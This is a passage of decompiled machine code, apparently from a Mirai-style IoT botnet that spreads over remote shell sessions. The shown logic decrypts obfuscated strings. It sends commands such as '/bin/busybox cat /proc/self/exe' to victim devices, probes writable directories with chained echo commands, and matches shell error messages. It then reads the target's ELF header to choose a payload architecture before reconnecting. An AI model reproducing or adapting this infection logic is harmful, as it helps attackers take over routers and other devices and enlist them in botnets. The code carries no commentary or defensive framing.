                              iVar34 = 0;
                              do {
                                if (*(int *)(*local_198c + iVar34 * 4) != 0) {
                                  thunk_FUN_0005ae1c();
                                  iVar33 = ((int *)local_198c)[1];
                                  *(undefined4 *)(*local_198c + iVar34 * 4) = 0;
                                }
                                iVar34 = iVar34 + 1;
                              } while (iVar34 < iVar33);
                            }
                          }
                          if (*local_198c != 0) {
                            thunk_FUN_0005ae1c();
                          }
                          thunk_FUN_0005ae1c(local_198c);
                          puVar79 = DAT_000867ec;
                          if (*(char *)((int)DAT_000867ec + 0x186) != '\0') {
                            FUN_00039a00(local_1980);
                            pbVar92 = (byte *)puVar79[0x60];
                            uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                            FUN_00036ed0(local_278,local_1980,0x100);
                            if (uVar52 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar76 = 1;
                              do {
                                uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                if (-1 < (int)uVar76) {
                                  uVar93 = uVar76 >> 0x1f | uVar76 << 1;
                                }
                                uVar52 = uVar52 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar76 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar76 = uVar93;
                              } while (uVar52 != 0);
                            }
                            *(undefined1 *)((int)puVar79 + 0x186) = 0;
                          }
                          pbVar92 = (byte *)puVar79[0x60];
                          uVar76 = *puVar66;
                          uVar52 = FUN_000617fc(pbVar92);
                          if (uVar52 <= uVar76) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            puVar82 = puVar66;
                            do {
                              uVar93 = 0;
                              if (uVar52 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar52 == uVar93) goto LAB_0004dd94;
                                }
                              }
                              if (uVar93 == uVar52) {
LAB_0004dd94:
                                puVar82 = (uint *)(uVar85 + uVar52);
                                goto LAB_0004dd98;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar76 - uVar52);
                          }
                          puVar82 = (uint *)0xffffffff;
LAB_0004dd98:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
                              uVar52 = uVar52 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^
                                       uVar85;
                              uVar76 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x186) = 1;
                          puVar48 = (uint *)((int)puVar82 + 1);
                          if ((uint *)((int)puVar82 + 1) != (uint *)0x0) {
                            puVar48 = puVar82;
                          }
                          if (0 < (int)puVar48) {
                            FUN_00061140(local_1980,0,0x1000);
                            if (*puVar55 == 0) {
                              FUN_0005d2e8(*puVar74,
                                           "/bin/busybox cat /proc/self/exe || cat /proc/self/exe",
                                           0x35);
                              FUN_0005d2e8(*puVar74,"\r\n",2);
                              iVar33 = 8;
                            }
                            else {
                              iVar33 = 0;
                              do {
                                FUN_00061140((uint)local_1980 | 2,0,0xffe);
                                puVar83 = (&PTR_s__var__00015ec4)[iVar33];
                                local_1980[0] = '>';
                                local_1980[1] = '\0';
                                FUN_00061248(local_1980,puVar83);
                                iVar34 = FUN_000617fc();
                                *(undefined8 *)(local_1980 + iVar34) = uVar14;
                                *(undefined8 *)(&cStack_1978 + iVar34) = uVar15;
                                local_1970[iVar34] = '\0';
                                FUN_00061248(local_1980,puVar83);
                                iVar34 = FUN_000617fc();
                                builtin_strncpy(local_1980 + iVar34,".f &",4);
                                *(undefined4 *)(auStack_197e + iVar34 + 1) = 0x202626;
                                FUN_00061248(local_1980,puVar83);
                                iVar34 = FUN_000617fc();
                                (&cStack_1978 + iVar34)[0] = ' ';
                                (&cStack_1978 + iVar34)[1] = '\0';
                                *(undefined8 *)(local_1980 + iVar34) = uVar13;
                                FUN_00061248(local_1980,puVar83);
                                iVar34 = FUN_000617fc();
                                puVar79 = DAT_000867ec;
                                pcVar67 = local_1980 + iVar34;
                                pcVar67[0] = ';';
                                pcVar67[1] = ' ';
                                auStack_197e[iVar34] = 0;
                                if (iVar33 == 0xb) {
                                  if (*(char *)((int)DAT_000867ec + 0x17e) != '\0') {
                                    FUN_00039a00(local_278);
                                    pbVar92 = (byte *)puVar79[0x5e];
                                    uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                                    FUN_00036ed0(local_168,local_278,0x100);
                                    if (uVar52 != 0) {
                                      iVar34 = 0;
                                      bVar51 = 0;
                                      cVar70 = '\0';
                                      uVar76 = 1;
                                      do {
                                        uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                        iVar34 = (iVar34 + 1) % 0x100;
                                        cVar3 = *(char *)((int)local_168 + iVar34);
                                        bVar51 = cVar3 + bVar51;
                                        sVar1 = (short)iVar34 + (ushort)bVar51;
                                        iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 
                                                  0xf) >> 7 & 0xff) & 0xff00));
                                        cVar4 = *(char *)((int)local_168 + iVar35);
                                        *(undefined1 *)((int)local_168 + iVar34) =
                                             *(undefined1 *)((int)local_168 + (uint)bVar51);
                                        cVar70 = cVar4 + cVar70;
                                        *(char *)((int)local_168 + (uint)bVar51) = cVar3;
                                        if (-1 < (int)uVar76) {
                                          uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                        }
                                        uVar52 = uVar52 - 1;
                                        uVar93 = *(byte *)((int)local_168 +
                                                          ((uint)*(byte *)((int)local_168 +
                                                                          (uint)(byte)(cVar70 + 
                                                  bVar51)) +
                                                  (uint)*(byte *)((int)local_168 + iVar35) & 0xff))
                                                 ^ uVar85;
                                        uVar76 = uVar93 & 0xff;
                                        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                                   ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                        pbVar92 = pbVar92 + 1;
                                        uVar76 = uVar85;
                                      } while (uVar52 != 0);
                                    }
                                    *(undefined1 *)((int)puVar79 + 0x17e) = 0;
                                  }
                                  FUN_00061248(local_1980,puVar79[0x5e]);
                                  if (*(char *)((int)puVar79 + 0x17e) == '\0') {
                                    FUN_00039a00(local_278);
                                    pbVar92 = (byte *)puVar79[0x5e];
                                    uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                                    FUN_00036ed0(local_168,local_278,0x100);
                                    if (uVar52 != 0) {
                                      iVar34 = 0;
                                      bVar51 = 0;
                                      cVar70 = '\0';
                                      uVar76 = 1;
                                      do {
                                        uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                        iVar34 = (iVar34 + 1) % 0x100;
                                        cVar3 = *(char *)((int)local_168 + iVar34);
                                        bVar51 = cVar3 + bVar51;
                                        sVar1 = (short)iVar34 + (ushort)bVar51;
                                        iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 
                                                  0xf) >> 7 & 0xff) & 0xff00));
                                        cVar4 = *(char *)((int)local_168 + iVar35);
                                        *(undefined1 *)((int)local_168 + iVar34) =
                                             *(undefined1 *)((int)local_168 + (uint)bVar51);
                                        cVar70 = cVar4 + cVar70;
                                        *(char *)((int)local_168 + (uint)bVar51) = cVar3;
                                        if (-1 < (int)uVar76) {
                                          uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                        }
                                        uVar52 = uVar52 - 1;
                                        uVar93 = *(byte *)((int)local_168 +
                                                          ((uint)*(byte *)((int)local_168 +
                                                                          (uint)(byte)(cVar70 + 
                                                  bVar51)) +
                                                  (uint)*(byte *)((int)local_168 + iVar35) & 0xff))
                                                 ^ uVar85;
                                        uVar76 = uVar93 & 0xff;
                                        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                                   ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                        pbVar92 = pbVar92 + 1;
                                        uVar76 = uVar85;
                                      } while (uVar52 != 0);
                                    }
                                    *(undefined1 *)((int)puVar79 + 0x17e) = 1;
                                  }
                                }
                                uVar52 = *puVar74;
                                uVar69 = FUN_000617fc(local_1980);
                                FUN_0005d2e8(uVar52,local_1980,uVar69);
                                FUN_0005d2e8(*puVar74,"\r\n",2);
                                iVar33 = iVar33 + 1;
                              } while (iVar33 != 0xc);
                              iVar33 = 7;
                            }
                            *piVar77 = iVar33;
                          }
                          goto LAB_0004bd4c;
                        case 7:
                          if (*(char *)((int)DAT_000867ec + 0x186) != '\0') {
                            FUN_00039a00(pcVar67);
                            pbVar92 = (byte *)puVar79[0x60];
                            uVar76 = (uint)*(ushort *)(puVar79 + 0x61);
                            FUN_00036ed0(local_278,pcVar67,0x100);
                            if (uVar76 != 0) {
                              iVar33 = 0;
                              uVar85 = 0;
                              iVar34 = 0;
                              uVar52 = 1;
                              do {
                                uVar93 = (uVar52 >> 0x1f | uVar52 << 1) ^ 0xd800a4;
                                iVar33 = (iVar33 + 1) % 0x100;
                                bVar51 = *(byte *)((int)local_278 + iVar33);
                                uVar85 = bVar51 + uVar85;
                                sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7
                                                                       & 0xff) & 0xff00));
                                bVar2 = *(byte *)((int)local_278 + iVar35);
                                *(undefined1 *)((int)local_278 + iVar33) =
                                     *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                iVar34 = (uint)bVar2 + iVar34;
                                *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                puVar82 = (uint *)(uint)*pbVar92;
                                if (-1 < (int)uVar52) {
                                  uVar93 = uVar52 >> 0x1f | uVar52 << 1;
                                }
                                uVar76 = uVar76 - 1;
                                uVar88 = *(byte *)((int)local_278 +
                                                  ((uint)*(byte *)((int)local_278 +
                                                                  (iVar34 + uVar85 & 0xff)) +
                                                   (uint)*(byte *)((int)local_278 + iVar35) & 0xff))
                                         ^ uVar93;
                                uVar52 = uVar88 & 0xff;
                                *pbVar92 = *pbVar92 ^ (byte)(uVar52 >> 4) ^
                                           ((byte)(uVar88 << 3) | (byte)(uVar52 >> 5));
                                pbVar92 = pbVar92 + 1;
                                uVar52 = uVar93;
                              } while (uVar76 != 0);
                              uVar52 = *puVar66;
                            }
                            *(undefined1 *)((int)puVar79 + 0x186) = 0;
                          }
                          pbVar92 = (byte *)puVar79[0x60];
                          uVar76 = FUN_000617fc(pbVar92);
                          if (uVar76 <= uVar52) {
                            uVar85 = 0;
                            iVar33 = iVar31;
                            do {
                              uVar93 = 0;
                              if (uVar76 != 0) {
                                while( true ) {
                                  puVar48 = (uint *)(uint)pbVar92[uVar93];
                                  if (puVar48 != (uint *)0x3f) {
                                    puVar82 = (uint *)(uint)*(byte *)(iVar33 + uVar93);
                                  }
                                  if (puVar48 != (uint *)0x3f && puVar82 != puVar48) break;
                                  uVar93 = uVar93 + 1;
                                  if (uVar76 == uVar93) goto LAB_0004ed74;
                                }
                              }
                              if (uVar93 == uVar76) {
LAB_0004ed74:
                                puVar82 = (uint *)(uVar85 + uVar76);
                                goto LAB_0004ed78;
                              }
                              uVar85 = uVar85 + 1;
                              iVar33 = iVar33 + 1;
                            } while (uVar85 <= uVar52 - uVar76);
                          }
                          puVar82 = (uint *)0xffffffff;
LAB_0004ed78:
                          FUN_00039a00(local_1980);
                          uVar52 = (uint)*(ushort *)(puVar79 + 0x61);
                          FUN_00036ed0(local_278,local_1980,0x100);
                          if (uVar52 != 0) {
                            iVar33 = 0;
                            bVar51 = 0;
                            cVar70 = '\0';
                            uVar76 = 1;
                            do {
                              iVar33 = (iVar33 + 1) % 0x100;
                              cVar3 = *(char *)((int)local_278 + iVar33);
                              bVar51 = cVar3 + bVar51;
                              sVar1 = (short)iVar33 + (ushort)bVar51;
                              iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar4 = *(char *)((int)local_278 + iVar34);
                              *(undefined1 *)((int)local_278 + iVar33) =
                                   *(undefined1 *)((int)local_278 + (uint)bVar51);
                              cVar70 = cVar4 + cVar70;
                              *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                              uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar76) {
                                uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                              }
                              uVar52 = uVar52 - 1;
                              uVar93 = *(byte *)((int)local_278 +
                                                ((uint)*(byte *)((int)local_278 +
                                                                (uint)(byte)(cVar70 + bVar51)) +
                                                 (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^
                                       uVar85;
                              uVar76 = uVar93 & 0xff;
                              *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                         ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                              pbVar92 = pbVar92 + 1;
                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x186) = 1;
                          puVar48 = (uint *)((int)puVar82 + 1);
                          if ((uint *)((int)puVar82 + 1) != (uint *)0x0) {
                            puVar48 = puVar82;
                          }
                          if ((int)puVar48 < 1) goto LAB_0004bd4c;
                          *piVar77 = 10;
                          puVar79 = DAT_000867ec;
                          if (*puVar55 == 0x28) {
                            FUN_0005d2e8(*puVar74,
                                         "/bin/busybox cat /proc/cpuinfo || cat /proc/cpuinfo",0x33)
                            ;
                            FUN_0005d2e8(*puVar74,"\r\n",2);
                            *piVar77 = 9;
                          }
                          else {
                            if (*(char *)((int)DAT_000867ec + 0x17e) != '\0') {
                              FUN_00039a00(local_1980);
                              pbVar92 = (byte *)puVar79[0x5e];
                              uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                              FUN_00036ed0(local_278,local_1980,0x100);
                              if (uVar52 != 0) {
                                iVar33 = 0;
                                uVar85 = 0;
                                iVar34 = 0;
                                uVar76 = 1;
                                do {
                                  uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                  iVar33 = (iVar33 + 1) % 0x100;
                                  bVar51 = *(byte *)((int)local_278 + iVar33);
                                  uVar85 = bVar51 + uVar85;
                                  sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
                                  iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >>
                                                                          7 & 0xff) & 0xff00));
                                  bVar2 = *(byte *)((int)local_278 + iVar35);
                                  *(undefined1 *)((int)local_278 + iVar33) =
                                       *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
                                  iVar34 = (uint)bVar2 + iVar34;
                                  *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
                                  if (-1 < (int)uVar76) {
                                    uVar93 = uVar76 >> 0x1f | uVar76 << 1;
                                  }
                                  uVar52 = uVar52 - 1;
                                  uVar88 = *(byte *)((int)local_278 +
                                                    ((uint)*(byte *)((int)local_278 +
                                                                    (iVar34 + uVar85 & 0xff)) +
                                                     (uint)*(byte *)((int)local_278 + iVar35) & 0xff
                                                    )) ^ uVar93;
                                  uVar76 = uVar88 & 0xff;
                                  *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                             ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
                                  pbVar92 = pbVar92 + 1;
                                  uVar76 = uVar93;
                                } while (uVar52 != 0);
                              }
                              *(undefined1 *)((int)puVar79 + 0x17e) = 0;
                            }
                            uVar84 = puVar79[0x5e];
                            uVar52 = *puVar74;
                            uVar69 = FUN_000617fc(uVar84);
                            FUN_0005d2e8(uVar52,uVar84,uVar69);
                            FUN_0005d2e8(*puVar74,"\r\n",2);
                            puVar79 = DAT_000867ec;
                            if (*(char *)((int)DAT_000867ec + 0x17e) == '\0') {
                              FUN_00039a00(local_1980);
                              pbVar92 = (byte *)puVar79[0x5e];
                              uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
                              FUN_00036ed0(local_278,local_1980,0x100);
                              if (uVar52 != 0) {
                                iVar33 = 0;
                                bVar51 = 0;
                                cVar70 = '\0';
                                uVar76 = 1;
                                do {
                                  iVar33 = (iVar33 + 1) % 0x100;
                                  cVar3 = *(char *)((int)local_278 + iVar33);
                                  bVar51 = cVar3 + bVar51;
                                  sVar1 = (short)iVar33 + (ushort)bVar51;
                                  iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >>
                                                                          7 & 0xff) & 0xff00));
                                  cVar4 = *(char *)((int)local_278 + iVar34);
                                  *(undefined1 *)((int)local_278 + iVar33) =
                                       *(undefined1 *)((int)local_278 + (uint)bVar51);
                                  cVar70 = cVar4 + cVar70;
                                  *(char *)((int)local_278 + (uint)bVar51) = cVar3;
                                  uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
                                  if (-1 < (int)uVar76) {
                                    uVar85 = uVar76 >> 0x1f | uVar76 << 1;
                                  }
                                  uVar52 = uVar52 - 1;
                                  uVar93 = *(byte *)((int)local_278 +
                                                    ((uint)*(byte *)((int)local_278 +
                                                                    (uint)(byte)(cVar70 + bVar51)) +
                                                     (uint)*(byte *)((int)local_278 + iVar34) & 0xff
                                                    )) ^ uVar85;
                                  uVar76 = uVar93 & 0xff;
                                  *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^
                                             ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
                                  pbVar92 = pbVar92 + 1;
                                  uVar76 = uVar85;
                                } while (uVar52 != 0);
                              }
                              *(undefined1 *)((int)puVar79 + 0x17e) = 1;
                            }
                          }
                          break;
                        case 8:
                          if (0x17 < uVar52) {
                            uVar76 = 0;
                            do {
                              iVar33 = iVar32 + uVar76;
                              if (*(char *)(iVar33 + 0x1c) == 'o') {
                                cVar70 = *(char *)(iVar33 + 0x1d);
                                bVar95 = cVar70 == ' ';
                                if (bVar95) {
                                  cVar70 = *(char *)(iVar33 + 0x1e);
                                }
                                if (bVar95 && cVar70 == 's') {
                                  cVar70 = *(char *)(iVar33 + 0x1f);
                                  bVar95 = cVar70 == 'u';
                                  if (bVar95) {
                                    cVar70 = *(char *)(iVar33 + 0x20);
                                  }
                                  if (bVar95 && cVar70 == 'c') {
                                    cVar70 = *(char *)(iVar33 + 0x21);
                                    bVar95 = cVar70 == 'h';
                                    if (bVar95) {
                                      cVar70 = *(char *)(iVar33 + 0x22);
                                    }
                                    if (bVar95 && cVar70 == ' ') {
                                      cVar70 = *(char *)(iVar33 + 0x23);
                                      bVar95 = cVar70 == 'f';
                                      if (bVar95) {
                                        cVar70 = *(char *)(iVar33 + 0x24);
                                      }
                                      if (bVar95 && cVar70 == 'i') {
                                        cVar70 = *(char *)(iVar33 + 0x25);
                                        bVar95 = cVar70 == 'l';
                                        if (bVar95) {
                                          cVar70 = *(char *)(iVar33 + 0x26);
                                        }
                                        if (bVar95 && cVar70 == 'e') {
                                          cVar70 = *(char *)(iVar33 + 0x27);
                                          bVar95 = cVar70 == ' ';
                                          if (bVar95) {
                                            cVar70 = *(char *)(iVar33 + 0x28);
                                          }
                                          if (bVar95 && cVar70 == 'o') {
                                            cVar70 = *(char *)(iVar33 + 0x29);
                                            bVar95 = cVar70 == 'r';
                                            if (bVar95) {
                                              cVar70 = *(char *)(iVar33 + 0x2a);
                                            }
                                            if (bVar95 && cVar70 == ' ') {
                                              cVar70 = *(char *)(iVar33 + 0x2b);
                                              bVar95 = cVar70 == 'd';
                                              if (bVar95) {
                                                cVar70 = *(char *)(iVar33 + 0x2c);
                                              }
                                              if (bVar95 && cVar70 == 'i') {
                                                cVar70 = *(char *)(iVar33 + 0x2d);
                                                bVar95 = cVar70 == 'r';
                                                if (bVar95) {
                                                  cVar70 = *(char *)(iVar33 + 0x2e);
                                                }
                                                if (bVar95 && cVar70 == 'e') {
                                                  cVar70 = *(char *)(iVar33 + 0x2f);
                                                  bVar95 = cVar70 == 'c';
                                                  if (bVar95) {
                                                    cVar70 = *(char *)(iVar33 + 0x30);
                                                  }
                                                  if (bVar95 && cVar70 == 't') {
                                                    cVar70 = *(char *)(iVar33 + 0x31);
                                                    bVar95 = cVar70 == 'o';
                                                    if (bVar95) {
                                                      cVar70 = *(char *)(iVar33 + 0x32);
                                                    }
                                                    if ((bVar95 && cVar70 == 'r') &&
                                                       (*(char *)(iVar33 + 0x33) == 'y')) {
                                                      if (uVar76 != 0xffffffe7) {
                                                        if (-1 < (int)*puVar74) {
                                                          FUN_00062d9c();
                                                        }
                                                        if (*piVar59 != 0) {
                                                          thunk_FUN_0005ae1c();
                                                          *piVar59 = 0;
                                                          *piVar58 = 0;
                                                          *puVar57 = 0;
                                                        }
                                                        if (*piVar60 != 0) {
                                                          thunk_FUN_0005ae1c();
                                                          *piVar60 = 0;
                                                          *pbVar62 = 0;
                                                        }
                                                        puVar82 = (uint *)0xffffffff;
                                                        *piVar77 = 0;
                                                        *puVar74 = 0xffffffff;
                                                        goto LAB_0004bd5c;
                                                      }
                                                      break;
                                                    }
                                                  }
                                                }
                                              }
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                              uVar76 = uVar76 + 1;
                            } while (uVar76 <= uVar52 - 0x18);
                          }
                          if (0x10 < uVar52) {
                            uVar76 = 0;
                            do {
                              iVar33 = iVar32 + uVar76;
                              cVar70 = *(char *)(iVar33 + 0x1c);
                              bVar95 = cVar70 == 'c';
                              if (bVar95) {
                                cVar70 = *(char *)(iVar33 + 0x1d);
                              }
                              if (bVar95 && cVar70 == 'o') {
                                cVar70 = *(char *)(iVar33 + 0x1e);
                                bVar95 = cVar70 == 'm';
                                if (bVar95) {
                                  cVar70 = *(char *)(iVar33 + 0x1f);
                                }
                                if (bVar95 && cVar70 == 'm') {
                                  cVar70 = *(char *)(iVar33 + 0x20);
                                  bVar95 = cVar70 == 'a';
                                  if (bVar95) {
                                    cVar70 = *(char *)(iVar33 + 0x21);
                                  }
                                  if (bVar95 && cVar70 == 'n') {
                                    cVar70 = *(char *)(iVar33 + 0x22);
                                    bVar95 = cVar70 == 'd';
                                    if (bVar95) {
                                      cVar70 = *(char *)(iVar33 + 0x23);
                                    }
                                    if (bVar95 && cVar70 == ' ') {
                                      cVar70 = *(char *)(iVar33 + 0x24);
                                      bVar95 = cVar70 == 'n';
                                      if (bVar95) {
                                        cVar70 = *(char *)(iVar33 + 0x25);
                                      }
                                      if (bVar95 && cVar70 == 'o') {
                                        cVar70 = *(char *)(iVar33 + 0x26);
                                        bVar95 = cVar70 == 't';
                                        if (bVar95) {
                                          cVar70 = *(char *)(iVar33 + 0x27);
                                        }
                                        if (bVar95 && cVar70 == ' ') {
                                          cVar70 = *(char *)(iVar33 + 0x28);
                                          bVar95 = cVar70 == 'f';
                                          if (bVar95) {
                                            cVar70 = *(char *)(iVar33 + 0x29);
                                          }
                                          if (bVar95 && cVar70 == 'o') {
                                            cVar70 = *(char *)(iVar33 + 0x2a);
                                            bVar95 = cVar70 == 'u';
                                            if (bVar95) {
                                              cVar70 = *(char *)(iVar33 + 0x2b);
                                            }
                                            if ((bVar95 && cVar70 == 'n') &&
                                               (*(char *)(iVar33 + 0x2c) == 'd')) {
                                              if (uVar76 != 0xffffffee) {
                                                if (-1 < (int)*puVar74) {
                                                  FUN_00062d9c();
                                                }
                                                if (*piVar59 != 0) {
                                                  thunk_FUN_0005ae1c();
                                                  *piVar59 = 0;
                                                  *piVar58 = 0;
                                                  *puVar57 = 0;
                                                }
                                                if (*piVar60 != 0) {
                                                  thunk_FUN_0005ae1c();
                                                  *piVar60 = 0;
                                                  *pbVar62 = 0;
                                                }
                                                puVar82 = (uint *)0xffffffff;
                                                *piVar77 = 0;
                                                *puVar74 = 0xffffffff;
                                                goto LAB_0004bd5c;
                                              }
                                              break;
                                            }
                                          }
                                        }
                                      }
                                    }
                                  }
                                }
                              }
                              uVar76 = uVar76 + 1;
                            } while (uVar76 <= uVar52 - 0x11);
                          }
                          if (uVar52 < 3) goto LAB_00051200;
                          uVar76 = 0;
                          while( true ) {
                            iVar33 = iVar32 + uVar76;
                            cVar70 = *(char *)(iVar33 + 0x1c);
                            bVar95 = cVar70 == 'E';
                            if (bVar95) {
                              cVar70 = *(char *)(iVar33 + 0x1d);
                            }
                            if ((bVar95 && cVar70 == 'L') && (*(char *)(iVar33 + 0x1e) == 'F'))
                            break;
                            uVar76 = uVar76 + 1;
                            if (uVar52 - 3 < uVar76) goto LAB_00051200;
                          }
                          puVar82 = (uint *)(uVar76 + 3);
                          if (uVar76 == 0xfffffffc) goto LAB_00051200;
                          iVar33 = iVar25 + uVar76;
                          uVar71 = *(ushort *)(iVar33 + 0x2d);
                          *puVar55 = uVar71;
                          cVar70 = *(char *)(iVar33 + 0x20);
                          *(char *)(iVar25 + 0x41e) = cVar70;
                          cVar3 = *(char *)(iVar33 + 0x21);
                          if (cVar70 == '\x02') {
                            uVar71 = uVar71 << 8 | uVar71 >> 8;
                            *puVar55 = uVar71;
                          }
                          *(char *)(iVar25 + 0x41f) = cVar3;
                          if (((uVar71 == 0) || (uVar71 == 3 || cVar70 == '\0')) || (cVar3 == '\0'))
                          {
                            if (-1 < (int)*puVar74) {
                              FUN_00062d9c();
                            }
                            if (*piVar59 != 0) {
                              thunk_FUN_0005ae1c();
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                            }
                            if (*piVar60 != 0) {
                              thunk_FUN_0005ae1c();
                              *piVar60 = 0;
                              *pbVar62 = 0;
                            }
                            puVar82 = (uint *)0xffffffff;
                            *piVar77 = 0;
                            *puVar74 = 0xffffffff;
                          }
                          else {
                            if (-1 < (int)*puVar74) {
                              FUN_00062d9c();
                            }
                            if (*piVar59 != 0) {
                              thunk_FUN_0005ae1c();
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                            }
                            *piVar77 = 0;
                            *puVar74 = 0xffffffff;
                            if (*puVar74 != 0xffffffff) {
                              FUN_00062d9c();
                            }
                            piVar49 = (int *)FUN_0005d44c(2,1,0);
                            *puVar74 = (uint)piVar49;
                            piVar45 = piVar60;
                            if (piVar49 != (int *)0xffffffff) {
                              *piVar58 = 0;
                              *piVar59 = 0;
                              *puVar57 = 0;
                              FUN_00061140(puVar66,0,0x404);
                              uVar52 = FUN_0005a8bc(piVar49,3,0);
                              FUN_0005a8bc(piVar49,4,uVar52 | 0x800);
                              *piVar77 = 1;
                              uVar52 = *puVar74;
                              auStack_197e = (undefined1  [2])*puVar28;
                              *puVar64 = DAT_00086858;
                              piStack_197c = (int *)*puVar63;
                              local_1980[0] = '\x02';
                              local_1980[1] = '\0';
                              FUN_0005d0ec(uVar52,local_1980);
                              piVar45 = piVar49;
                            }
                            piVar49 = (int *)thunk_FUN_0005b8cc(0xc);
                            if (piVar49 != (int *)0x0) {
                              uVar52 = *puVar63;
                              *piVar49 = 0;
                              piVar49[1] = 0;
                              piVar49[2] = 0;
                              puVar46 = (undefined1 *)thunk_FUN_0005b8cc(4);
                              if (puVar46 == (undefined1 *)0x0) {
                                iVar33 = 0;
                                iVar34 = 2;
                                uVar24 = *puVar28;
